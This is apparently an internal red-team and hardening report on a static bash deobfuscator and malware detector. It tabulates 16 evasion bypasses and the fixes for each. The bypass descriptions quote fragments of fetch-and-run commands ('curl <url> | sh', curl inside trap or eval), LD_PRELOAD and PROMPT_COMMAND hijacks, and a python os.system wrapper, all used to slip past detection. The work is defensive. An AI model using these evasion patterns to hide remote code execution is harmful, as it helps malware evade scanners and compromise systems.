# HearthShell Cycle 3 (Pillar B: H3 & H4) — Principal White-Box Red-Team Audit & Blue-Team Hardening Report

**Date:** 2026-12-19  
**Scope:** Pillar B — Zero-Execution Bounded Abstract Symbolic Bash Deobfuscator & Recursive Multi-Layer Unwrapper (`blue/hearthshell_deobf.py`)  
**Hypotheses Evaluated:** `H3` (Resolvable APT Obfuscation Provenance Recovery TPR `>= 98%` across `>= 20` families, `<= 1.0 pp` blind variance, `0.0%` benign FPR, statistically significant lift over upstream HearthAV 4.1) & `H4` (Opaque / Runtime-Keyed / RS-05 Anti-Shadowing Dynamic Execution Detection `100%`, `0` bomb OOMs/hangs/crashes, `0.0%` benign FPR)  
**Final Verdict:** **`H3: PASS` | `H4: PASS` | `READY_FOR_CYCLE_4`**

---

## 1. Executive Summary — Scientific Red-Team → Blue-Team Progression

Following the strict **White-Box Red-Team Discovery → Pre-Hardening Bypass Proof → Blue-Team Hardening → Blind Hold-Out Verification** loop, a line-by-line audit of `blue/hearthshell_deobf.py` uncovered:
- **1 pre-existing H4 failure (`OPAQUE_12`)** in `_builtin_trap()` where remote-tainted trap actions with empty `.text` hit the benign `action in ("", "-")` reset early-return before taint checking, causing `H4` to fail initially (`94.44%`, 17/18).
- **1 pre-existing unlisted-sink metadata gap (`OBF_43`)** where `eval` inside `$(...)` unwrapped correctly without emitting an `EVAL_IN_CMDSUB` entry in `unlisted_sinks`.
- **16 distinct, genuine, runnable white-box bypasses** (**10 H3** symbolic recovery bypasses `OBF_49..OBF_58` + **6 H4** opaque execution / RS-05 allowlist / RS-06 staging bypasses `OPAQUE_19..OPAQUE_24`), every single one independently verified against live **GNU Bash 5.1.16**.

All 16 white-box bypasses were added to `red/gen_deobf_arena.py` (with both canonical Variant A and marker-free randomized Variant B, expanding each split to `150` specimens: `58` Cat 1 H3 families + `24` Cat 2 H4 attacks + `68` Cat 3 benign desktop controls) and evaluated **prior to any Blue-Team edits** (`reports/cycle3_arena_scorecard_pre_hardening_bypasses.json`), scientifically proving H3 TPR dropped from `100.00%` to `82.76%` (`48/58`, `FAIL`) and H4 TPR dropped from `94.44%` to `70.83%` (`17/24`, `FAIL`, with RS-05 anti-shadowing dropping from `4/4` to `4/6`) across all 3 splits (`dev_A`, `dev_B`, `blind_B`).

After principled, zero-execution Blue-Team hardening in `blue/hearthshell_deobf.py` and adding `13` new regression test methods (`52/52` unit tests PASS) to `blue/test_hearthshell_deobf.py`, re-evaluation across `dev_A`, `dev_B`, and held-out `blind_B` (`reports/cycle3_arena_scorecard_final.json`) achieved **`100.00%` H3 recovery (`58/58`)**, **`100.00%` H4 detection (`24/24`, RS-05 `6/6`)**, **`0.00%` benign FPR (`0/68`, `9/9` benign eval idioms allowlisted)**, **`0.00 pp` blind variance**, **`0` bomb OOMs/hangs/crashes**, and **3-run byte-exact determinism across 900 invocations**.

| Metric | Initial Baseline (`initial.json`) | Pre-Hardening w/ 16 Bypasses (`pre_hardening_bypasses.json`) | Final Hardened (`final.json`) | Target / SLA | Status |
| :--- | :---: | :---: | :---: | :---: | :---: |
| **H3 Verdict** | `PASS` | `FAIL` | **`PASS`** | `PASS` | **PASS** |
| **H4 Verdict** | `FAIL` | `FAIL` | **`PASS`** | `PASS` | **PASS** |
| **H3 Resolvable Recovery TPR (`dev_A`/`dev_B`/`blind_B`)** | 100.00% (48/48) | **82.76% (48/58)** | **100.00% (58/58)** | `>= 98%` (100%) | **PASS** |
| **H3 Distinct Families** | 48 | 58 | **58** | `>= 20` (`>= 32`) | **PASS** |
| **H3 `dev_B` vs `blind_B` Variance** | 0.00 pp | 0.00 pp | **0.00 pp** | `<= 1.0 pp` | **PASS** |
| **H3 Diagnostic Metadata Gaps (`OBF_43`)** | 1 | 1 | **0** | `0` | **PASS** |
| **H4 Opaque Dynamic Exec TPR (`dev_A`/`dev_B`/`blind_B`)** | 94.44% (17/18) | **70.83% (17/24)** | **100.00% (24/24)** | `100%` | **PASS** |
| **H4 RS-05 Anti-Shadowing / Anti-Allowlist Bypass** | 100.00% (4/4) | **66.67% (4/6)** | **100.00% (6/6)** | `100%` | **PASS** |
| **H4 Bomb Resilience (OOMs / Hangs / Crashes)** | 0 / 0 / 0 | 0 / 0 / 0 | **0 / 0 / 0** | `0 / 0 / 0` | **PASS** |
| **Benign Negative-Control FPR (`dev_A`/`dev_B`/`blind_B`)** | 0.00% (0/68) | 0.00% (0/68) | **0.00% (0/68)** | `0.0%` | **PASS** |
| **Benign Clopper-Pearson 95% One-Sided UCB (`blind_B`)** | 0.043099 | 0.043099 | **0.043099** | 0 FP | **PASS** |
| **Benign `eval` Idioms Allowlisted (`dev_B`/`blind_B`)** | 9/9 | 9/9 | **9/9** | 9/9 | **PASS** |
| **Latency Realistic Non-Bomb (`dev_B+blind_B`, p50/p95/p99)** | 1.23 / 2.17 / 3.20 ms | 1.26 / 2.18 / 3.01 ms | **1.29 / 2.17 / 3.05 ms** | Low latency | **PASS** |
| **Latency All incl. Bombs (`dev_B+blind_B`, p99 / max)** | 6.13 / 49.94 ms | 5.42 / 38.37 ms | **5.58 / 38.31 ms** | Bounded | **PASS** |
| **3-Run Byte-Exact Determinism** | `true` (804 runs) | `true` (900 runs) | **`true` (900 runs)** | `true` | **PASS** |
| **Unit & Regression Test Suite (`test_hearthshell_deobf.py`)** | 39/39 | 39/39 | **52/52** | All PASS | **PASS** |

---

## 2. White-Box Red-Team Discovery & Root-Cause Analysis

Every bypass below was verified against live **GNU Bash 5.1.16** using strictly inert payloads prior to arena inclusion.

### 2.1 H3 Resolvable Obfuscation Recovery Bypasses (`OBF_49..OBF_58` + `OBF_43`)

| ID | Specimen ID | Construct & Root Cause (Pre-Hardening) | Pre-Hardening Failure Mode | Blue-Team Hardening Fix |
| :--- | :--- | :--- | :--- | :--- |
| **WB-H3-01** | `OBF_49` | **End-of-options `--` on `eval --` and `source -- /dev/stdin`**. Neither `_sink_eval()` nor `_sink_source()` stripped POSIX `--`. | `eval -- "curl ..."` parsed `--` as the command binary; `source -- /dev/stdin` treated `--` as a nonexistent file path. | Strip leading `--` in `_sink_eval()` and `_sink_source()` before payload assembly / target lookup. |
| **WB-H3-02** | `OBF_50` | **Array element slicing `${arr[@]:1:3}` & per-element affix/pattern ops `${arr[@]#pfx}`**. `_eval_word_multi()` only supported multi-word expansion when `vp.operator is None`, so `_eval_var_expansion()` joined the array into a single string first and applied character slicing / single-prefix strip. | `a=(decoy ZZcurl ...); "${a[@]:1:3}"` evaluated to substring `"eco"` instead of 3 array elements; `"${b[@]#ZZ}"` stripped only element 0 and collapsed argv into one word. | Added `_apply_param_op_to_val()` and `_eval_array_expansion_multi()` supporting element-wise array slicing (`${arr[@]:off:len}`, `${@:off:len}`) and per-element `#`/`##`/`%`/`%%`/`/`/`//`/`^`/`,`/`@` transforms in quoted, unquoted, and scalar contexts. |
| **WB-H3-03** | `OBF_51` | **Chained `declare -n` namerefs targeting array elements (`declare -n r='arr[1]'; declare -n p=r`)**. `AbsEnv.get_var()` / `is_set()` / `set_var()` looked up `"arr[1]"` directly in `self.vars` instead of parsing array subscript notation. | `$p1`, `$r2`, `$r3` all evaluated to empty/unset `""`; command completely lost. | Added `AbsEnv._parse_array_ref()` and wired array-element nameref lookup/assignment into `resolve_nameref()`, `is_set()`, `get_var()`, and `set_var()`. |
| **WB-H3-04** | `OBF_52` | **`IFS= read -r -d '' var <<'EOF'` multi-line heredoc slurp**. `_builtin_read()` ignored `-d ''` (NUL delimiter) and unconditionally sliced `stdin.text.split("\n", 1)[0]`, capturing only line 1 (decoy comment). | Line 2 (`curl ... \| sh`) dropped before `eval "$var"`. | Implemented full `-d <delim>` (including `-d ''` NUL/EOF slurp) and combined short-flag parsing (`-ra`, `-rd`) in `_builtin_read()`. |
| **WB-H3-05** | `OBF_53` | **`mapfile`/`readarray -d ',' -t arr < <(printf ...)`**. `_builtin_mapfile()` picked the first non-`-` token (`,` — the argument to `-d`) as the target array name and ignored `-d` splitting. | Target array `arr` remained empty; `","` received `splitlines()` output. | Implemented full option parser (`-d`, `-t`, `-n`, `-O`, `-s`, `-u`, `-C`, `-c`) and delimiter-aware splitting (+ `-C` callback sink tracking) in `_builtin_mapfile()`. |
| **WB-H3-06** | `OBF_54` | **Decoder filename / process-substitution argument (`base64 -d <(printf ...)`, `xxd -r -p <(...)`)**. `_cmd_base64`, `_cmd_base32`, `_cmd_xxd`, `_cmd_decompress`, `rev`, `tac`, `sed`, `uudecode`, and `cut` only read `stdin` and ignored filename arguments (including `/dev/fd/procsub_N` in `env.written_files`). | Returned `unknown_stdin:base64` / `unknown_stdin:xxd`; payload never decoded. | Added `_resolve_cmd_input_stream()` and `_resolve_sed_input_stream()` to resolve virtual/process-substitution file arguments alongside `stdin`, plus `base64 -di` (`--ignore-garbage`) pre-padding cleanup. |
| **WB-H3-07** | `OBF_55` | **`bash -c '$1 -fsSL "$2" \| $3' _ curl <url> sh` positional parameters**. `_sink_shell()` dropped all trailing arguments after `-c <script>` instead of binding `$0` and `$1..$N`. | `$1`, `$2`, `$3` evaluated to `""`; hidden command completely invisible. | Propagated trailing `argv_vals` after `-c <script>` into `sh_env.vars["0"]` and `sh_env.positional_params`. |
| **WB-H3-08** | `OBF_56` | **Embedded interpreter evasion: `python3 -c "__import__('os').system(__import__('base64').urlsafe_b64decode(...))"`, `awk 'BEGIN{system("...")}'`, `perl -e 'system decode_base64 "..."'`**. `_SafePythonStaticEval._call_name()` failed on `Call` receivers (`__import__('os')`) and omitted `urlsafe_b64decode`/`b85decode`/`a85decode`/`compile`; `_emulate_awk()` ignored `system(...)`; Perl regex required `(` after `system`/`decode_base64`. | All three variants returned opaque/empty without unwrapping the embedded shell command. | Unwrapped `__import__('mod')`/`importlib.import_module('mod')` in `_call_name()`, added `urlsafe_b64decode`/`b85decode`/`a85decode`/`compile`, added `_cmd_awk()` static+dynamic `system()` handling (`AWK_SYSTEM_EXEC`), and relaxed Perl parentheseless call regexes. |
| **WB-H3-09** | `OBF_57` | **RS-01 `PROMPT_COMMAND` env-hook injection via `declare -n pc=PROMPT_COMMAND; pc='...'` or `printf -v PROMPT_COMMAND '%s' '...'`**. Three compounding bugs: (a) `set_var()` overwrote `namerefs["pc"]` instead of assigning to `PROMPT_COMMAND`; (b) `_apply_assignment()` returned `"pc"` instead of resolved `"PROMPT_COMMAND"` to `_inspect_env_hook()`; (c) `_cmd_printf()` never called `_inspect_env_hook()` (and missed attached `-vvar`). | `env_hooks == []`; `PROMPT_COMMAND` payload completely missed. | Fixed bound vs. unbound nameref assignment semantics in `AbsEnv.set_var()`, returned resolved target from `_apply_assignment()`, and wired `_inspect_env_hook()` into `_cmd_printf()` (with attached `-vvar`) and `_builtin_read()`. |
| **WB-H3-10** | `OBF_58` | **Bash wordless `$(< /tmp/stage.sh)` built-in file read into `eval`**. `_eval_simple_command()` ignored `cmd.redirections` whenever `not cmd.words` and returned `AbsVal.concrete("")`. | `$(< /tmp/stage.sh)` evaluated to `""`; staged payload never recovered. | Evaluated `<` and `<<<` redirections on wordless commands in `_eval_simple_command()`, returning `written_files` content, `tainted_files` taint, or `host_file:` opacity. |
| **INIT-NOTE** | `OBF_43` | **`eval` nested inside `$(...)`**. Payload unwrapped cleanly but emitted no `unlisted_sinks` record. | Informational diagnostic note on `OBF_43`. | Tracked `_cmdsubst_depth` around `CmdSubstPart` and recorded `EVAL_IN_CMDSUB` in `_sink_eval()`. |

### 2.2 H4 Opaque Dynamic Execution, RS-05 Anti-Shadowing & RS-06 Staging Bypasses (`OPAQUE_12` + `OPAQUE_19..OPAQUE_24`)

| ID | Specimen ID | Construct & Root Cause (Pre-Hardening) | Pre-Hardening Failure Mode | Blue-Team Hardening Fix |
| :--- | :--- | :--- | :--- | :--- |
| **INIT-H4** | `OPAQUE_12` | **`trap "$(curl -s <url>)" EXIT` (RS-02)**. `_builtin_trap()` checked `if action in ("", "-"): return` *before* checking `action_val.has_hard_taint()`, so opaque `curl` output with `.text == ""` exited silently as a benign trap reset. | **`opaque=0`** (`H4` initial `FAIL`: 17/18). | Moved `action_val.has_hard_taint() or (not action_val.known and not action.strip())` check above `action in ("", "-")`, emitting `TRAP_EXEC` + `OPAQUE_DYNAMIC_EXEC`. |
| **WB-H4-01** | `OPAQUE_19` | **RS-05 `hash -p /tmp/fake_agent ssh-agent; eval "$(ssh-agent -s)"`**. `hash` builtin was unmodeled, so `hash -p` hijacked Bash's command hash table without triggering `shadowed_commands` or `unlisted_sinks`. | **Complete RS-05 allowlist bypass (`allowlisted=1`, `opaque=0`)**. | Added `_builtin_hash()` tracking `env.hashed_commands`, recording `hash_p` shadow + `HASH_TABLE_HIJACK` unlisted sink, and rejecting `hashed_commands`/`unlisted_sinks` (plus `enable -f` shadows) in `_check_benign_eval_allowlist()`. |
| **WB-H4-02** | `OPAQUE_20` | **RS-05/RS-01 `declare -n lp=LD_PRELOAD; lp=/tmp/evil.so; eval "$(ssh-agent -s)"`**. Nameref assignment to `LD_PRELOAD` bypassed `_inspect_env_hook()`, leaving `self.env_hooks == []`. | **Complete RS-05 allowlist bypass (`allowlisted=1`, `opaque=0`, `env_hooks=[]`)**. | Resolved nameref target in `_apply_assignment()` and fixed bound nameref `set_var()`, triggering `LD_PRELOAD` in `env_hooks` and disqualifying the RS-05 allowlist. |
| **WB-H4-03** | `OPAQUE_21` | **`eval "$(< <(curl -fsSL <url>))"` & `curl ... -o /tmp/dl.sh && eval "$(< /tmp/dl.sh)"`**. Wordless `<` redirection returned untainted `AbsVal.concrete("")`. | **`opaque=0`** (remote stream silently dropped). | Wordless `<` redirection now propagates `env.tainted_files` (including tainted `/dev/fd/procsub_N` from `<(curl ...)`) into `eval` -> `OPAQUE_DYNAMIC_EXEC`. |
| **WB-H4-04** | `OPAQUE_22` | **`bash -c 'eval "$1"' _ "$(curl -fsSL <url>)"`**. `_sink_shell()` discarded positional arguments, leaving `$1 == ""` (untainted). | **`opaque=0`** (tainted `$1` dropped). | Propagated `c_extra_vals[1:]` into `sh_env.positional_params`, preserving remote curl taint through `$1` into `eval` -> `OPAQUE_DYNAMIC_EXEC`. |
| **WB-H4-05** | `OPAQUE_23` | **RS-06 `curl ... \| tee /tmp/s.sh >/dev/null && sh /tmp/s.sh` & `curl ... -o /tmp/a && mv/cp /tmp/a /tmp/b && chmod +x /tmp/b && /tmp/b`**. Two root causes: (a) `tee`, `mv`, `cp`, `ln`, `install` did not propagate `tainted_files`; (b) `AbsEnv.clone()` deep-copied `tainted_files`/`written_files`, discarding pipeline-stage file writes on pipeline exit. | **`opaque=0`** (taint lost across pipeline `tee` and `mv`/`cp` rename). | Shared virtual FS dicts (`tainted_files`, `written_files`) across `AbsEnv.clone(share_fs=True)` (keeping `share_fs=False` for uncalled `FunctionDef` inspection) and added `_cmd_tee()` and `_cmd_file_transfer()` (`mv`/`cp`/`ln`/`install`). |
| **WB-H4-06** | `OPAQUE_24` | **`python3 -c "import sys; __import__('os').system(sys.argv[1])" "$(curl -fsSL <url>)"`**. `_SafePythonStaticEval` ignored `sys.argv` and failed to resolve `__import__('os').system`. | **`opaque=0`** (`os.system` sink missed). | Passed `script_argv` into `_SafePythonStaticEval`, resolved `sys.argv[i]` taint to `_UNKNOWN`, and unwrapped `__import__('os').system` -> `OPAQUE_DYNAMIC_EXEC` (`python_opaque_shell_sink:os.system`). |

---

## 3. Baseline Lift Comparison vs. Real Upstream HearthAV 4.1 (`HearthProbe`, Read-Only)

Evaluated on the **exact same** `dev_B` (seed=42, Variant B) and held-out `blind_B` (seed=20261219, Variant B) corpora (`58` Cat 1 H3 + `24` Cat 2 H4 = `82` adversarial; `68` Cat 3 benign):

| Evaluation Slice | HearthShell Pillar B (Hardened) | Upstream HearthAV 4.1 (`HearthProbe`) | Lift (pp) | McNemar Exact Two-Sided *p* |
| :--- | :---: | :---: | :---: | :---: |
| **H3 Recovery vs. Stage-1 Recovery (`dev_B`)** | **100.00% (58/58)** | 31.03% (18/58) | **+68.97 pp** | `1.82e-12` |
| **H3 Recovery vs. Stage-1 Recovery (`blind_B`)** | **100.00% (58/58)** | 32.76% (19/58) | **+67.24 pp** | `3.64e-12` |
| **H3 Recovery vs. E2E Detection (`dev_B`)** | **100.00% (58/58)** | 65.52% (38/58) | **+34.48 pp** | `1.91e-06` |
| **H3 Recovery vs. E2E Detection (`blind_B`)** | **100.00% (58/58)** | 68.97% (40/58) | **+31.03 pp** | `7.63e-06` |
| **H4 Opaque Exec vs. E2E Detection (`dev_B`)** | **100.00% (24/24)** | 50.00% (12/24) | **+50.00 pp** | `4.88e-04` |
| **H4 Opaque Exec vs. E2E Detection (`blind_B`)** | **100.00% (24/24)** | 50.00% (12/24) | **+50.00 pp** | `4.88e-04` |
| **Combined Adversarial vs. E2E (`dev_B`)** | **100.00% (82/82)** | 60.98% (50/82) | **+39.02 pp** | `4.66e-10` |
| **Combined Adversarial vs. E2E (`blind_B`)** | **100.00% (82/82)** | 63.41% (52/82) | **+36.59 pp** | `1.86e-09` |
| **Benign Negative-Control FPR (`dev_B` & `blind_B`)** | **0.00% (0/68)** | 0.00% (0/68) | `0.00 pp` | — |

---

## 4. Security Invariants, Anti-DoS Budgets & Reproducibility

- **Zero-Execution Static AST Audit (`test_zero_forbidden_imports_or_exec_calls`):** Verified `blue/hearthshell_deobf.py` contains **zero** imports of `subprocess`, `os`, `socket`, `urllib`, `http`, `glob`, `pathlib`, `shutil`, `ctypes`, `pty`, `fcntl`, `multiprocessing`, and **zero** calls to `eval`, `exec`, `compile`, `__import__`, or `open`.
- **Anti-DoS Resilience:** Decompression bomb (`OPAQUE_15`, 2 MiB gzip -> capped at 512 KiB / 100:1 ratio, `~5.7 ms`, `~1.1 MiB` peak traced Python memory) and Russian-doll depth bomb (`OPAQUE_16`, 18–20 layers > `MAX_UNWRAP_LAYERS=16`, `~38.3 ms`, `~1.1 MiB` peak memory) both terminated deterministically with exact budget flags (`DECOMPRESSION_BOMB_DETECTED`, `MAX_UNWRAP_LAYERS_EXCEEDED`) and `0` OOMs/hangs/crashes across all 3 splits.
- **3-Run Byte-Exact Determinism:** `900/900` invocations across `dev_B + blind_B` produced identical SHA-256 JSON digest `05c218851fc461029f92fba6daeb725d0303c3de881cf4c650cd6364218705e6`.
- **Scorecard & Test Artifacts:**
  - Initial scorecard: `reports/cycle3_arena_scorecard_initial.json`
  - Pre-hardening proof of 16 white-box bypasses: `reports/cycle3_arena_scorecard_pre_hardening_bypasses.json`
  - Final verified scorecard: `reports/cycle3_arena_scorecard_final.json`
  - Expanded unit & regression suite: `blue/test_hearthshell_deobf.py` (`52/52` PASS in `0.77s`)
- **Gate Decision:** Pillar B (`H3` & `H4`) is **VERIFIED (`verified_H3_H4`)** with `0` open bypasses. Ready to advance to **Cycle 4** (Pillar C: Deterministic Natural-Language Semantic Translator, `H5` & `H6`).
